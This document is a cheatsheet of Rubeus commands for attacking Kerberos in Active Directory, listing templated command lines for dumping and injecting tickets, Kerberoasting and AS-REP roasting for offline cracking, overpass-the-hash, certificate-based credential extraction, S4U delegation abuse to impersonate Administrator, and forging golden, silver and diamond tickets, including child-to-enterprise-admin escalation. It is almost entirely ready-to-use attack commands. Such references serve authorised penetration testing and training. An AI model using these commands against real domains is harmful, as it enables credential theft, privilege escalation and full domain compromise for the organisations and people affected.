# Rubeus Cheatsheet

```cmd
:: === Ticket Triage & Management ===
Rubeus.exe triage
Rubeus.exe dump /service:krbtgt /nowrap
Rubeus.exe ptt /ticket:<BASE64_OR_KIRBI>
Rubeus.exe purge
Rubeus.exe renew /ticket:<BASE64_OR_KIRBI> /ptt
Rubeus.exe describe /ticket:<BASE64_OR_KIRBI>

:: === Roasting ===
Rubeus.exe kerberoast /stats
Rubeus.exe kerberoast /rc4opsec /outfile:kerberoast.txt
Rubeus.exe kerberoast /user:<USER> /outfile:kerberoast.txt
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt
Rubeus.exe asreproast /user:<USER> /format:hashcat /outfile:asrep.txt

:: === Overpass-the-Hash / asktgt ===
Rubeus.exe asktgt /user:<USER> /domain:<DOMAIN> /aes256:<AES256_KEY> /ptt
Rubeus.exe asktgt /user:<USER> /domain:<DOMAIN> /rc4:<NTLM_HASH> /ptt
Rubeus.exe asktgt /user:<USER> /domain:<DOMAIN> /aes256:<AES256_KEY> /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt

:: === PKINIT (Certificate Auth) & UnPAC-the-Hash ===
Rubeus.exe asktgt /user:<USER> /certificate:C:\AD\Tools\cert.pfx /password:<PFX_PASS> /domain:<DOMAIN> /dc:<DC> /ptt
Rubeus.exe asktgt /user:<USER> /certificate:C:\AD\Tools\cert.pfx /password:<PFX_PASS> /getcredentials /domain:<DOMAIN> /dc:<DC> /show

:: === Delegation & S4U ===
Rubeus.exe monitor /interval:5 /targetuser:<DC_NAME>$ /nowrap
Rubeus.exe s4u /user:<USER> /aes256:<AES256_KEY> /impersonateuser:Administrator /msdsspn:cifs/<TARGET> /ptt
Rubeus.exe s4u /user:<USER> /aes256:<AES256_KEY> /impersonateuser:Administrator /msdsspn:time/<TARGET> /altservice:cifs,http,host /ptt
Rubeus.exe s4u /user:FakePC$ /password:"P@ss123!" /impersonateuser:Administrator /msdsspn:cifs/<TARGET> /ptt

:: === Forged Tickets ===
Rubeus.exe golden /aes256:<KRBTGT_AES256> /sid:<DOMAIN_SID> /ldap /user:Administrator /ptt
Rubeus.exe golden /aes256:<CHILD_KRBTGT_AES256> /sid:<CHILD_SID> /sids:<ENTERPRISE_ADMIN_SID> /ldap /user:Administrator /domain:<CHILD_DOMAIN> /ptt
Rubeus.exe silver /service:cifs/<TARGET> /aes256:<SERVICE_AES256> /sid:<DOMAIN_SID> /user:Administrator /domain:<DOMAIN> /ptt
Rubeus.exe silver /service:host/<TARGET> /aes256:<SERVICE_AES256> /sid:<DOMAIN_SID> /user:Administrator /domain:<DOMAIN> /ptt
Rubeus.exe silver /service:rpcss/<TARGET> /aes256:<SERVICE_AES256> /sid:<DOMAIN_SID> /user:Administrator /domain:<DOMAIN> /ptt
Rubeus.exe diamond /user:<USER> /password:'<PASSWORD>' /enctype:aes256 /ticketuser:Administrator /ticketid:500 /groups:512,513,518,519,520 /krbkey:<KRBTGT_AES256> /ptt
```

